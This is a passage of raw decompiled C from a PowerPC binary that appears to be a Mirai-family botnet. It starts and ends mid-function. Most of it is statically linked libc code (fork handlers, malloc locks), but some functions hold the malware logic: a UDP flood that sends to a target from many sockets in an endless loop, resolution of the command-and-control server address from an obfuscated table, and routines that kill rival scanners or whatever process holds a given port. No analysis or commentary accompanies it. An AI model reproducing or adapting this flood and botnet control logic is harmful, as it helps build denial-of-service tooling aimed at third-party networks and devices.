  local_58 = attack_get_opt_int(param_3,param_4,1,1);
  memset(&local_68,0,0x10);
  __s = (char *)attack_get_opt_str(param_3,param_4,0x1d,0);
  bVar12 = attack_get_opt_int(param_3,param_4,0x1e,0);
  if (sVar10 == -1) {
    uVar6 = rand_next();
    sVar10 = (short)(uVar6 % 0xfbff) + 0x400;
  }
  if (__s == (char *)0x0) {
    if (((uVar5 & 0xffff) != 1) || (uVar11 != 1)) {
      uVar6 = rand_next();
      uVar15 = (uint)uVar11 - (uVar5 & 0xffff);
      sVar4 = uVar5 + (uVar6 - (uVar6 / uVar15) * uVar15);
    }
  }
  else {
    sVar4 = strlen(__s);
  }
  bVar16 = (sVar9 == -1) << 1;
  for (iVar14 = 0; iVar14 < (int)param_1; iVar14 = iVar14 + 1) {
    pvVar7 = calloc(0xffff,1);
    *(void **)((int)pvVar2 + iVar14 * 4) = pvVar7;
    sVar13 = sVar9;
    if ((bool)(bVar16 >> 1 & 1)) {
      uVar5 = rand_next();
      sVar13 = (short)(uVar5 % 0xd8ef) + 10000;
    }
    *(short *)param_2->sa_data = sVar13;
    iVar8 = socket(2,2,0x11);
    *(int *)((int)pvVar3 + iVar14 * 4) = iVar8;
    if (iVar8 == -1) {
      _restgpr_14_x();
      return;
    }
    local_68.sa_family = 2;
    local_68.sa_data[2] = '\0';
    local_68.sa_data[3] = '\0';
    local_68.sa_data[4] = '\0';
    local_68.sa_data[5] = '\0';
    local_68.sa_data._0_2_ = sVar10;
    bind(iVar8,&local_68,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      iVar1 = *(int *)(param_2 + 1);
      uVar5 = rand_next();
      *(uint *)(param_2->sa_data + 2) = (uVar5 >> ((byte)param_2[1].sa_data[2] & 0x3f)) + iVar1;
    }
    connect(iVar8,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  bVar16 = ((char)local_58 == '\0') << 1;
  bVar17 = (bVar12 == 0) << 1;
  do {
    for (iVar14 = 0; iVar14 != param_1 << 2; iVar14 = iVar14 + 4) {
      if (__s == (char *)0x0) {
        __buf = *(char **)((int)pvVar2 + iVar14);
        if (!(bool)(bVar16 >> 1 & 1)) {
          rand_str(__buf,sVar4 & 0xffff);
        }
        if ((bool)(bVar17 >> 1 & 1)) goto LAB_100045e4;
        for (iVar8 = 0; iVar8 < (int)(uint)bVar12; iVar8 = iVar8 + 1) {
          send(*(int *)((int)pvVar3 + iVar14),__buf,sVar4 & 0xffff,0x4000);
        }
      }
      else {
        iVar8 = 0;
        sVar4 = strlen(__s);
        __buf = __s;
        if ((bool)(bVar17 >> 1 & 1)) {
LAB_100045e4:
          send(*(int *)((int)pvVar3 + iVar14),__buf,sVar4 & 0xffff,0x4000);
        }
        else {
          for (; iVar8 < (int)(uint)bVar12; iVar8 = iVar8 + 1) {
            send(*(int *)((int)pvVar3 + iVar14),__s,sVar4 & 0xffff,0x4000);
          }
        }
      }
    }
  } while( true );
}

// ---- huawei_kill @ 10004658 ----

void huawei_kill(void)

{
  kill(*(__pid_t *)PTR_huawei_scanner_pid_100be8b4,9);
  return;
}

// ---- teardown_connection @ 1000471c ----

void teardown_connection(void)

{
  undefined *puVar1;
  
  puVar1 = PTR_fd_serv_100be8e0;
  if (*(int *)PTR_fd_serv_100be8e0 != -1) {
    close(*(int *)PTR_fd_serv_100be8e0);
  }
  *(undefined4 *)puVar1 = 0xffffffff;
  sleep(1);
  _restgpr_30_x();
  return;
}

// ---- resolve_cnc_addr @ 10004768 ----

void resolve_cnc_addr(void)

{
  undefined *puVar1;
  char *__cp;
  int iVar2;
  byte *pbVar3;
  uint uVar4;
  in_addr local_28 [10];
  
  table_unlock_val(1);
  __cp = (char *)table_retrieve_val(1,0);
  iVar2 = inet_aton(__cp,local_28);
  puVar1 = PTR_srv_addr_100be8e4;
  if (iVar2 == 0) {
    pbVar3 = (byte *)resolv_lookup(__cp);
    table_lock_val(1);
    if (pbVar3 != (byte *)0x0) {
      iVar2 = *(int *)(pbVar3 + 4);
      uVar4 = rand_next();
      puVar1 = PTR_srv_addr_100be8e4;
      *(undefined4 *)(PTR_srv_addr_100be8e4 + 4) =
           *(undefined4 *)(iVar2 + (uVar4 - (uVar4 / *pbVar3) * (uint)*pbVar3) * 4);
      resolv_entries_free(pbVar3);
      *(undefined2 *)(puVar1 + 2) = 0xe22b;
    }
  }
  else {
    *(in_addr_t *)(PTR_srv_addr_100be8e4 + 4) = local_28[0].s_addr;
    *(undefined2 *)(puVar1 + 2) = 0xe22b;
    table_lock_val(1);
  }
  _restgpr_29_x();
  return;
}

// ---- nvr_scanner_kill @ 10004c68 ----

void nvr_scanner_kill(void)

{
  kill(*(__pid_t *)PTR_nvr_scanner_pid_100be918,9);
  return;
}

// ---- killer_kill_by_port @ 10005574 ----

void killer_kill_by_port(undefined4 param_1)

{
  byte bVar1;
  ulonglong uVar2;
  undefined4 extraout_var;
  undefined4 extraout_var_00;
  undefined4 extraout_var_01;
  undefined4 extraout_var_02;
  int iVar3;
  undefined4 uVar4;
  int iVar5;
  char *pcVar6;
  DIR *__dirp;
  ssize_t sVar7;
  DIR *__dirp_00;
  dirent64 *pdVar8;
  __pid_t __pid;
  byte *pbVar9;
  ulonglong uVar10;
  byte *pbVar11;
  int iVar12;
  int iVar13;
  ulonglong uVar14;
  byte in_cr0;
  byte in_cr1;
  byte in_cr2;
  byte in_cr3;
  byte unaff_cr4;
  byte in_cr5;
  byte in_cr6;
  byte in_cr7;
  char acStack_2268 [4096];
  char acStack_1268 [4096];
  byte local_268 [516];
  undefined2 local_64;
  undefined2 local_62;
  undefined1 local_60;
  undefined1 auStack_54 [36];
  uint local_30;
  
  local_30 = (uint)(in_cr0 & 0xf) << 0x1c | (uint)(in_cr1 & 0xf) << 0x18 |
             (uint)(in_cr2 & 0xf) << 0x14 | (uint)(in_cr3 & 0xf) << 0x10 |
             (uint)(unaff_cr4 & 0xf) << 0xc | (uint)(in_cr5 & 0xf) << 8 | (uint)(in_cr6 & 0xf) << 4
             | (uint)(in_cr7 & 0xf);
  memset(acStack_1268,0,0x1000);
  memset(acStack_2268,0,0x1000);
  memset(local_268,0,0x201);
  memset(auStack_54,0,0x10);
  util_itoa(param_1,0x10,&local_64);
  iVar3 = util_strlen(&local_64);
  if (iVar3 == 2) {
    local_62 = local_64;
    local_60 = 0;
    local_64 = 0x3030;
  }
  table_unlock_val(0xc);
  table_unlock_val(0xd);
  table_unlock_val(0xe);
  iVar3 = open64(PTR_s__proc_net_tcp_100be988,0);
  if (iVar3 != -1) {
LAB_10005758:
    do {
      iVar5 = util_fdgets(local_268,0x200,iVar3);
      if (iVar5 == 0) goto LAB_100057b0;
      iVar5 = 0;
LAB_1000567c:
      bVar1 = local_268[iVar5];
      if (bVar1 == 0) goto LAB_10005758;
      if (bVar1 != 0x3a) goto LAB_10005678;
      iVar13 = iVar5 + 2;
      do {
        iVar12 = iVar13;
        bVar1 = local_268[iVar12];
        iVar13 = iVar12 + 1;
        uVar2 = (ulonglong)bVar1 & 0xffffffffffffffdf;
      } while ((bVar1 & 0xdf) != 0);
      pbVar11 = local_268 + iVar5 + 2;
      local_268[iVar12] = bVar1 & 0xdf;
      uVar4 = util_strlen(pbVar11);
      iVar5 = util_stristr(pbVar11,uVar4,&local_64);
      if (iVar5 != -1) {
        iVar5 = 0;
        uVar10 = uVar2;
        uVar14 = uVar2;
        pbVar11 = local_268 + iVar13;
        do {
          while( true ) {
            do {
              while( true ) {
                pbVar9 = pbVar11;
                pbVar11 = pbVar9 + 1;
                bVar1 = *pbVar11;
                iVar13 = iVar13 + 1;
                if (bVar1 == 0) goto LAB_10005748;
                if ((bVar1 != 0x20) && (bVar1 != 9)) break;
                uVar14 = 1;
              }
            } while ((int)uVar14 != 1);
            iVar5 = iVar5 + 1;
            if (iVar5 != 1) break;
            uVar10 = (ulonglong)(LZCOUNT(pbVar9[2] ^ 0x41) << 0x20) >> 0x25 | uVar10;
            uVar14 = uVar2;
          }
          uVar14 = uVar2;
        } while (iVar5 != 7);
LAB_10005748:
        iVar5 = iVar13;
        if (uVar10 != 0) {
          for (; bVar1 = local_268[iVar5], (bVar1 & 0xdf) != 0; iVar5 = iVar5 + 1) {
          }
          pbVar11 = local_268 + iVar13;
          local_268[iVar5] = bVar1 & 0xdf;
          iVar5 = util_strlen(pbVar11);
          if (iVar5 < 0x10) {
            util_strcpy(auStack_54,pbVar11);
            goto LAB_100057b0;
          }
        }
      }
    } while( true );
  }
LAB_10005660:
  iVar3 = 0;
LAB_10005664:
  _restgpr_21_x(iVar3);
  return;
LAB_10005678:
  iVar5 = iVar5 + 1;
  goto LAB_1000567c;
LAB_100057b0:
  close(iVar3);
  iVar3 = util_strlen(auStack_54);
  if (iVar3 != 0) {
    pcVar6 = (char *)table_retrieve_val(0xc,0);
    iVar3 = 0;
    __dirp = opendir(pcVar6);
    if (CONCAT44(extraout_var,__dirp) != 0) {
LAB_10005a18:
      while ((pdVar8 = readdir64(__dirp), CONCAT44(extraout_var_01,pdVar8) != 0 && (iVar3 == 0))) {
        if ((byte)(pdVar8->d_name[0] - 0x30U) < 10) {
          uVar4 = table_retrieve_val(0xc,0);
          pcVar6 = pdVar8->d_name;
          util_strcpy(acStack_1268,uVar4);
          iVar5 = util_strlen(acStack_1268);
          util_strcpy(acStack_1268 + iVar5,pcVar6);
          iVar5 = util_strlen(acStack_1268);
          uVar4 = table_retrieve_val(0xd,0);
          util_strcpy(acStack_1268 + iVar5,uVar4);
          sVar7 = readlink(acStack_1268,acStack_2268,0x1000);
          if (sVar7 != -1) {
            uVar4 = table_retrieve_val(0xc,0);
            util_strcpy(acStack_1268,uVar4);
            iVar5 = util_strlen(acStack_1268);
            util_strcpy(acStack_1268 + iVar5,pcVar6);
            iVar5 = util_strlen(acStack_1268);
            uVar4 = table_retrieve_val(0xe,0);
            util_strcpy(acStack_1268 + iVar5,uVar4);
            __dirp_00 = opendir(acStack_1268);
            if (CONCAT44(extraout_var_00,__dirp_00) != 0) {
              do {
                do {
                  do {
                    pdVar8 = readdir64(__dirp_00);
                    if ((CONCAT44(extraout_var_02,pdVar8) == 0) || (iVar3 != 0)) {
                      closedir(__dirp_00);
                      goto LAB_10005a18;
                    }
                    util_zero(acStack_2268,0x1000);
                    uVar4 = table_retrieve_val(0xc,0);
                    util_strcpy(acStack_1268,uVar4);
                    iVar5 = util_strlen(acStack_1268);
                    util_strcpy(acStack_1268 + iVar5,pcVar6);
                    iVar5 = util_strlen(acStack_1268);
                    uVar4 = table_retrieve_val(0xe,0);
                    util_strcpy(acStack_1268 + iVar5,uVar4);
                    iVar5 = util_strlen(acStack_1268);
                    util_strcpy(acStack_1268 + iVar5,PTR_DAT_100be98c);
                    iVar5 = util_strlen(acStack_1268);
                    util_strcpy(acStack_1268 + iVar5,pdVar8->d_name);
                    sVar7 = readlink(acStack_1268,acStack_2268,0x1000);
                  } while (sVar7 == -1);
                  uVar4 = util_strlen(acStack_2268);
                  iVar5 = util_stristr(acStack_2268,uVar4,auStack_54);
                } while (iVar5 == -1);
                __pid = util_atoi(pcVar6,10);
                iVar3 = 1;
                kill(__pid,9);
              } while( true );
            }
          }
        }
      }
      closedir(__dirp);
    }
    sleep(1);
    table_lock_val(0xc);
    table_lock_val(0xd);
    table_lock_val(0xe);
    goto LAB_10005664;
  }
  table_lock_val(0xc);
  table_lock_val(0xd);
  table_lock_val(0xe);
  goto LAB_10005660;
}

// ---- kill @ 10006e28 ----

int kill(__pid_t __pid,int __sig)

{
  int iVar1;
  byte in_cr0;
  
  syscall();
  if (!(bool)(in_cr0 & 1)) {
    return __pid;
  }
  iVar1 = __syscall_error();
  return iVar1;
}

// ---- __abort_fork_reset_child @ 10006f40 ----

void __abort_fork_reset_child(void)

{
  pthread_rwlock_init((pthread_rwlock_t *)PTR_lock_100bea20,(pthread_rwlockattr_t *)0x0);
  return;
}

// ---- __isoc23_strtol @ 100082f0 ----
void __isoc23_strtol(void)

{
  FUN_10008300();
  halt_baddata();
}

// ---- __isoc23_strtol_l @ 10008b30 ----

void __isoc23_strtol_l(void)

{
  ____strtol_l_internal();
  return;
}

// ---- __pthread_kill_internal @ 10009ae0 ----

void __pthread_kill_internal(void)

{
  __pthread_kill_implementation_constprop_0();
  return;
}

// ---- pthread_kill @ 10009af0 ----

int pthread_kill(pthread_t __threadid,int __signo)

{
  int iVar1;
  
  if (1 < __signo - 0x20U) {
    iVar1 = __pthread_kill_implementation_constprop_0(__threadid);
    return iVar1;
  }
  return 0x16;
}

// ---- __malloc_fork_lock_parent @ 1000fd80 ----

void __malloc_fork_lock_parent(void)

{
  int iVar1;
  int iVar2;
  undefined *puVar3;
  ulonglong uVar4;
  int *piVar5;
  char in_RESERVE;
  
  uVar4 = ZEXT48(PTR_perturb_byte_100beaac);
  if (PTR_perturb_byte_100beaac[5] != '\0') {
    do {
      piVar5 = (int *)(uVar4 + 0x20);
      iVar1 = *piVar5;
      if (iVar1 != 0) break;
      if (in_RESERVE != '\0') {
        iVar2 = storeWordConditionalIndexed(1,0,uVar4 + 0x20);
        *piVar5 = iVar2;
      }
    } while (in_RESERVE == '\0' && iVar1 != 0);
    instructionSynchronize();
    if (iVar1 != 0) {
      __lll_lock_wait_private();
    }
    puVar3 = PTR_main_arena_100beac4;
    uVar4 = ZEXT48(PTR_main_arena_100beac4);
LAB_1000fe00:
    do {
      piVar5 = (int *)uVar4;
      iVar1 = *piVar5;
      if (iVar1 == 0) {
        if (in_RESERVE != '\0') {
          iVar2 = storeWordConditionalIndexed(1,0,uVar4);
          *piVar5 = iVar2;
        }
        if (in_RESERVE == '\0' && iVar1 != 0) goto LAB_1000fe00;
      }
      instructionSynchronize();
      if (iVar1 != 0) {
        __lll_lock_wait_private(piVar5);
      }
      uVar4 = ZEXT48((undefined *)piVar5[0x112]);
    } while ((undefined *)piVar5[0x112] != puVar3);
  }
  return;
}

// ---- __malloc_fork_unlock_parent @ 1000fe70 ----

void __malloc_fork_unlock_parent(void)

{
  bool bVar1;
  int iVar2;
  int iVar3;
  undefined *puVar4;
  int *piVar5;
  ulonglong uVar6;
  char in_RESERVE;
  
  puVar4 = PTR_main_arena_100beac4;
  uVar6 = ZEXT48(PTR_perturb_byte_100beaac);
  bVar1 = PTR_perturb_byte_100beaac[5] == '\0';
  piVar5 = (int *)PTR_main_arena_100beac4;
  if (!bVar1) {
    do {
      sync(0);
      do {
        iVar2 = *piVar5;
        if (in_RESERVE != '\0') {
          iVar3 = storeWordConditionalIndexed(0,0,ZEXT48(piVar5));
          *piVar5 = iVar3;
          bVar1 = true;
        }
      } while (!bVar1);
      if (1 < iVar2) {
        __lll_lock_wake_private(piVar5);
      }
      bVar1 = (int *)piVar5[0x112] == (int *)puVar4;
      piVar5 = (int *)piVar5[0x112];
    } while (!bVar1);
    sync(0);
    do {
      piVar5 = (int *)(uVar6 + 0x20);
      iVar2 = *piVar5;
      if (in_RESERVE != '\0') {
        iVar3 = storeWordConditionalIndexed(0,0,uVar6 + 0x20);
        *piVar5 = iVar3;
        bVar1 = true;
      }
    } while (!bVar1);
    if (1 < iVar2) {
      __lll_lock_wake_private();
      return;
    }
  }
  return;
}

// ---- __malloc_fork_unlock_child @ 1000ff60 ----
void __malloc_fork_unlock_child(void)

{
  if (PTR_perturb_byte_100beaac[5] != '\0') {
    FUN_1000ff98();
    halt_baddata();
  }
  return;
}

// ---- fork @ 10015510 ----
__pid_t fork(void)

{
  bool bVar1;
  char cVar2;
  int iVar3;
  undefined *puVar4;
  undefined *puVar5;
  undefined *puVar6;
  int unaff__r2;
  undefined4 uVar7;
  int iVar8;
  __pid_t _Var9;
  int iVar10;
  uint *puVar11;
  undefined4 in__r4;
  undefined4 *puVar12;
  int *piVar13;
  int *piVar14;
  uint uVar15;
  int *piVar16;
  int *piVar17;
  byte in_cr0;
  byte in_cr1;
  byte in_cr2;
  byte in_cr3;
  byte unaff_cr4;
  byte in_cr5;
  byte in_cr6;
  byte in_cr7;
  undefined1 auStack_c8 [132];
  int local_44;
  uint local_38;
  
  local_38 = (uint)(in_cr0 & 0xf) << 0x1c | (uint)(in_cr1 & 0xf) << 0x18 |
             (uint)(in_cr2 & 0xf) << 0x14 | (uint)(in_cr3 & 0xf) << 0x10 |
             (uint)(unaff_cr4 & 0xf) << 0xc | (uint)(in_cr5 & 0xf) << 8 | (uint)(in_cr6 & 0xf) << 4
             | (uint)(in_cr7 & 0xf);
  iVar3 = *(int *)(unaff__r2 + -0x7500);
  local_44 = *(int *)(unaff__r2 + -0x7008);
  uVar7 = __run_prefork_handlers(iVar3 != 0);
  if (iVar3 == 0) {
    iVar8 = _Fork();
    if (iVar8 != 0) {
      FUN_10015828();
      halt_baddata();
    }
    *(int *)PTR___fork_generation_100becdc = *(int *)PTR___fork_generation_100becdc + 4;
  }
  else {
    if (PTR_100bece0 != (undefined *)0x0) {
      _Var9 = func_0x10000000(auStack_c8);
      return _Var9;
    }
    _IO_proc_file_chain_lock();
    _IO_list_lock();
    if (PTR___malloc_fork_lock_parent_100bece4 == (undefined *)0x0) {
      iVar8 = _Fork();
      if (iVar8 != 0) {
        thunk_FUN_100157e4();
        halt_baddata();
      }
    }
    else {
      __malloc_fork_lock_parent();
      iVar8 = _Fork();
      if (iVar8 != 0) {
        FUN_100157e4();
        halt_baddata();
      }
    }
    puVar5 = PTR__dl_stack_cache_lock_100becec;
    puVar4 = PTR___nptl_nthreads_100bece8;
    bVar1 = PTR_100becf4 != (undefined *)0x0;
    *(int *)PTR___fork_generation_100becdc = *(int *)PTR___fork_generation_100becdc + 4;
    puVar6 = PTR___default_pthread_attr_lock_100becf0;
    *(undefined4 *)puVar4 = 1;
    *(undefined4 *)puVar5 = 0;
    *(undefined4 *)puVar6 = 0;
    if (bVar1) {
      _Var9 = func_0x10000000();
      return _Var9;
    }
    if (PTR_100becf8 != (undefined *)0x0) {
      _Var9 = func_0x10000000();
      return _Var9;
    }
    if (PTR___getrandom_fork_subprocess_100becfc != (undefined *)0x0) {
      __getrandom_fork_subprocess();
    }
    if (PTR___abort_fork_reset_child_100bed00 != (undefined *)0x0) {
      __abort_fork_reset_child();
    }
    if (PTR___malloc_fork_unlock_child_100bed04 != (undefined *)0x0) {
      __malloc_fork_unlock_child();
    }
    for (iVar8 = _IO_iter_begin(); iVar10 = _IO_iter_end(), iVar8 != iVar10;
        iVar8 = _IO_iter_next(iVar8)) {
      puVar11 = (uint *)_IO_iter_file(iVar8);
      uVar15 = *puVar11 & 0x8000;
      if ((*puVar11 & 0x8000) == 0) {
        iVar10 = _IO_iter_file(iVar8);
        puVar11 = *(uint **)(iVar10 + 0x48);
        *puVar11 = uVar15;
        puVar11[1] = uVar15;
        puVar11[2] = uVar15;
      }
    }
    _IO_list_resetlock();
    _IO_proc_file_chain_resetlock();
    if (PTR_100bed08 != (undefined *)0x0) {
      _Var9 = func_0x10000000(auStack_c8);
      return _Var9;
    }
  }
  puVar6 = PTR__dl_in_flight_stack_100bed14;
  puVar5 = PTR__dl_load_tls_lock_100bed10;
  puVar4 = PTR__dl_load_lock_100bed0c;
  uVar15 = *(uint *)PTR__dl_in_flight_stack_100bed14;
  *(undefined4 *)PTR__dl_load_lock_100bed0c = 0;
  *(undefined4 *)(puVar4 + 4) = 0;
  *(undefined4 *)(puVar4 + 8) = 0;
  *(undefined4 *)(puVar4 + 0x10) = 0;
  *(undefined4 *)(puVar4 + 0x14) = 0;
  *(undefined4 *)(puVar4 + 0xc) = 1;
  *(undefined4 *)(puVar5 + 0xc) = 1;
  *(undefined4 *)puVar5 = 0;
  *(undefined4 *)(puVar5 + 4) = 0;
  *(undefined4 *)(puVar5 + 8) = 0;
  *(undefined4 *)(puVar5 + 0x10) = 0;
  *(undefined4 *)(puVar5 + 0x14) = 0;
  puVar4 = PTR__dl_stack_used_100becd4;
  if (uVar15 == 0) {
    piVar14 = *(int **)PTR__dl_stack_used_100becd4;
  }
  else {
    piVar17 = (int *)(uVar15 & 0xfffffffe);
    if ((uVar15 & 1) == 0) {
      iVar8 = *piVar17;
      piVar17 = (int *)piVar17[1];
      *(int **)(iVar8 + 4) = piVar17;
      *piVar17 = iVar8;
      piVar14 = *(int **)puVar4;
    }
    else {
      piVar14 = *(int **)PTR__dl_stack_used_100becd4;
      piVar13 = (int *)piVar14[1];
      piVar16 = piVar14;
      puVar12 = (undefined4 *)PTR__dl_stack_used_100becd4;
      if (piVar13 == (int *)PTR__dl_stack_used_100becd4) {
        piVar16 = *(int **)PTR__dl_stack_cache_100becd8;
        piVar13 = (int *)piVar16[1];
        puVar12 = (undefined4 *)PTR__dl_stack_cache_100becd8;
        if (piVar13 == (int *)PTR__dl_stack_cache_100becd8) goto LAB_10015a28;
      }
      if (piVar17 != piVar13) {
        __libc_assert_fail(PTR_s_l_>next_>prev____elem_100bed20,
                           PTR_s____sysdeps_nptl_fork_h_100bed1c,0x55,
                           PTR___PRETTY_FUNCTION___0_100bed18);
      }
      *piVar17 = (int)piVar16;
      piVar17[1] = (int)puVar12;
      *puVar12 = piVar17;
      piVar14 = *(int **)puVar4;
    }
LAB_10015a28:
    *(undefined4 *)puVar6 = 0;
  }
  if (piVar14 == (int *)puVar4) {
    piVar17 = *(int **)PTR__dl_stack_user_100bed2c;
    piVar14 = (int *)PTR__dl_stack_user_100bed2c;
    if (piVar17 == (int *)PTR__dl_stack_user_100bed2c) goto LAB_100156e4;
LAB_10015690:
    do {
      if (((int *)(unaff__r2 + -0x7500) != piVar17 + -0x18) &&
         (PTR___getrandom_reset_state_100bed28 != (undefined *)0x0)) {
        __getrandom_reset_state();
      }
      piVar17 = (int *)*piVar17;
    } while (piVar17 != piVar14);
  }
  else {
    do {
      puVar5 = PTR__dl_stack_cache_actsize_100bed24;
      if ((int *)(unaff__r2 + -0x7500) != piVar14 + -0x18) {
        cVar2 = *(char *)(piVar14 + 0x6a);
        piVar14[2] = 0;
        *(int *)puVar5 = piVar14[0x81] + *(int *)puVar5;
        if (cVar2 != '\0') {
          memset(piVar14 + 10,0,0x100);
          *(undefined1 *)(piVar14 + 0x6a) = 0;
          piVar17 = piVar14 + 0x4a;
          do {
            piVar17 = piVar17 + 1;
            if ((void *)*piVar17 != (void *)0x0) {
              memset((void *)*piVar17,0,0x100);
              *(undefined1 *)(piVar14 + 0x6a) = 1;
            }
          } while (piVar17 != piVar14 + 0x69);
        }
        if (PTR___getrandom_reset_state_100bed28 != (undefined *)0x0) {
          __getrandom_reset_state(piVar14 + -0x18);
        }
      }
      piVar14 = (int *)*piVar14;
    } while (piVar14 != (int *)puVar4);
    piVar17 = *(int **)PTR__dl_stack_user_100bed2c;
    piVar14 = (int *)PTR__dl_stack_user_100bed2c;
    if (piVar17 != (int *)PTR__dl_stack_user_100bed2c) goto LAB_10015690;
  }
  puVar5 = PTR__dl_stack_cache_100becd8;
  if (*(undefined **)puVar4 != puVar4) {
    *(undefined **)(*(undefined **)puVar4 + 4) = PTR__dl_stack_cache_100becd8;
    iVar8 = *(int *)puVar5;
    piVar17 = *(int **)(puVar4 + 4);
    *piVar17 = iVar8;
    *(int **)(iVar8 + 4) = piVar17;
    *(undefined4 *)puVar5 = *(undefined4 *)puVar4;
  }
LAB_100156e4:
  cVar2 = *(char *)(unaff__r2 + -0x72f6);
  piVar17 = *(int **)(unaff__r2 + -0x749c);
  iVar8 = *(int *)(unaff__r2 + -0x74a0);
  *(int **)(iVar8 + 4) = piVar17;
  *piVar17 = iVar8;
  *(undefined **)(puVar4 + 4) = puVar4;
  *(undefined **)puVar4 = puVar4;
  piVar14[1] = (int)piVar14;
  *piVar14 = (int)piVar14;
  iVar8 = unaff__r2 + -0x74a0;
  if (cVar2 == '\0') {
    *(undefined **)(unaff__r2 + -0x74a0) = puVar4;
    *(undefined **)(unaff__r2 + -0x749c) = puVar4;
    *(int *)(puVar4 + 4) = iVar8;
    sync(0);
    *(int *)puVar4 = iVar8;
  }
  else {
    *(int **)(unaff__r2 + -0x74a0) = piVar14;
    *(int **)(unaff__r2 + -0x749c) = piVar14;
    piVar14[1] = iVar8;
    sync(0);
    *piVar14 = iVar8;
  }
  __run_postfork_handlers(1,iVar3 != 0,uVar7,in__r4);
  if (local_44 != *(int *)(unaff__r2 + -0x7008)) {
    __stack_chk_fail();
  }
  return 0;
}

// ---- __register_atfork @ 10015b00 ----

undefined4
__register_atfork(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  bool bVar1;
  uint uVar2;
  undefined *__ptr;
  undefined4 uVar3;
  uint uVar4;
  undefined *puVar5;
  int iVar6;
  undefined *puVar7;
  undefined4 *puVar8;
  int iVar10;
  longlong lVar9;
  ulonglong uVar11;
  char in_RESERVE;
  byte bVar12;
  
  puVar5 = PTR_atfork_lock_100bed34;
  uVar11 = ZEXT48(PTR_atfork_lock_100bed34);
  do {
    iVar6 = *(int *)puVar5;
    if (iVar6 != 0) break;
    if (in_RESERVE != '\0') {
      uVar3 = storeWordConditionalIndexed(1,0,uVar11);
      *(undefined4 *)puVar5 = uVar3;
    }
  } while (in_RESERVE == '\0' && iVar6 != 0);
  instructionSynchronize();
  if (iVar6 != 0) {
    __lll_lock_wait_private(puVar5);
  }
  if (*(int *)(puVar5 + 8) == 0 && *(int *)(puVar5 + 0xc) == 0) {
    *(undefined **)(puVar5 + 0x18) = puVar5 + 0x20;
    *(undefined4 *)(puVar5 + 0x14) = 0x30;
    iVar10 = 0;
LAB_10015b8c:
    puVar8 = (undefined4 *)(*(int *)(puVar5 + 0x18) + iVar10 * 0x18);
  }
  else {
    iVar6 = *(int *)(puVar5 + 0x14);
    bVar12 = (iVar6 == -1) << 1;
    if (iVar6 == -1) goto LAB_10015cb0;
    iVar10 = *(int *)(puVar5 + 0x10);
    if (iVar10 != iVar6) goto LAB_10015b8c;
    puVar7 = puVar5 + 0x20;
    iVar6 = __libc_dynarray_emplace_enlarge(puVar5 + 0x10,puVar7,0x18);
    __ptr = *(undefined **)(puVar5 + 0x18);
    if (iVar6 == 0) {
      bVar12 = (__ptr == puVar7) << 1;
      if (__ptr != puVar7) {
        free(__ptr);
      }
      *(undefined4 *)(puVar5 + 0x10) = 0;
      *(undefined4 *)(puVar5 + 0x14) = 0xffffffff;
      *(undefined **)(puVar5 + 0x18) = puVar7;
      goto LAB_10015cb0;
    }
    iVar10 = *(int *)(puVar5 + 0x10);
    puVar8 = (undefined4 *)(__ptr + iVar10 * 0x18);
  }
  bVar12 = (puVar8 == (undefined4 *)0x0) << 1;
  *(int *)(puVar5 + 0x10) = iVar10 + 1;
  if (puVar8 != (undefined4 *)0x0) {
    uVar2 = *(uint *)(puVar5 + 0xc);
    iVar6 = *(int *)(puVar5 + 8);
    *puVar8 = param_1;
    puVar8[1] = param_2;
    uVar4 = uVar2 + 1;
    puVar8[2] = param_3;
    puVar8[3] = param_4;
    lVar9 = LZCOUNT(iVar6 + (uint)(0xfffffffffffffffe < (ulonglong)uVar2) | uVar4);
    bVar1 = (uint)lVar9 >> 5 == 0;
    if (!bVar1) {
      __libc_fatal(PTR_s_fork_handler_counter_overflow_100bed38);
    }
    *(uint *)(puVar5 + 0xc) = uVar4;
    iVar6 = iVar6 + (uint)(0xfffffffffffffffe < (ulonglong)uVar2);
    puVar8[5] = uVar4;
    *(int *)(puVar5 + 8) = iVar6;
    puVar8[4] = iVar6;
    sync(0);
    do {
      iVar6 = *(int *)puVar5;
      if (in_RESERVE != '\0') {
        uVar3 = storeWordConditionalIndexed((ulonglong)(lVar9 << 0x20) >> 0x25,0,uVar11);
        *(undefined4 *)puVar5 = uVar3;
        bVar1 = true;
      }
    } while (!bVar1);
    if (iVar6 < 2) {
      return 0;
    }
    __lll_lock_wake_private(puVar5);
    return 0;
  }
LAB_10015cb0:
  sync(0);
  do {
    iVar6 = *(int *)puVar5;
    if (in_RESERVE != '\0') {
      uVar3 = storeWordConditionalIndexed(0,0,uVar11);
      *(undefined4 *)puVar5 = uVar3;
      bVar12 = 2;
    }
  } while (!(bool)(bVar12 >> 1 & 1));
  if (1 < iVar6) {
    __lll_lock_wake_private(puVar5);
  }
  return 0xc;
}

// ---- __unregister_atfork @ 10015d50 ----
void __unregister_atfork(int param_1)

{
  bool bVar1;
  int iVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 uVar5;
  undefined *puVar6;
  undefined4 *puVar7;
  undefined4 *puVar8;
  uint uVar9;
  longlong lVar10;
  undefined4 *puVar11;
  undefined4 *puVar12;
  undefined4 *puVar13;
  bool bVar14;
  ulonglong uVar15;
  ulonglong uVar16;
  char in_RESERVE;
  byte bVar17;
  
  puVar6 = PTR_atfork_lock_100bed34;
  uVar16 = ZEXT48(PTR_atfork_lock_100bed34);
  do {
    iVar2 = *(int *)puVar6;
    if (iVar2 != 0) break;
    if (in_RESERVE != '\0') {
      uVar5 = storeWordConditionalIndexed(1,0,uVar16);
      *(undefined4 *)puVar6 = uVar5;
    }
  } while (in_RESERVE == '\0' && iVar2 != 0);
  instructionSynchronize();
  bVar17 = (iVar2 == 0) << 1;
  if (iVar2 != 0) {
    __lll_lock_wait_private(puVar6);
  }
  uVar9 = *(uint *)(puVar6 + 0x10);
  bVar1 = uVar9 == 0;
  if (bVar1) goto LAB_10015f4c;
  puVar8 = *(undefined4 **)(puVar6 + 0x18);
  puVar7 = puVar8;
  if ((uVar9 & 1) != 0) {
    puVar13 = puVar8;
    if (param_1 == puVar8[3]) {
LAB_10015e0c:
      puVar7 = puVar13 + 6;
      puVar8 = puVar8 + uVar9 * 6;
      if (puVar8 == puVar7) {
        lVar10 = 1;
      }
      else {
        lVar10 = ((longlong)(int)((uint)((int)puVar8 + (-0x18 - (int)puVar7)) >> 3) * 0xaaaaaab &
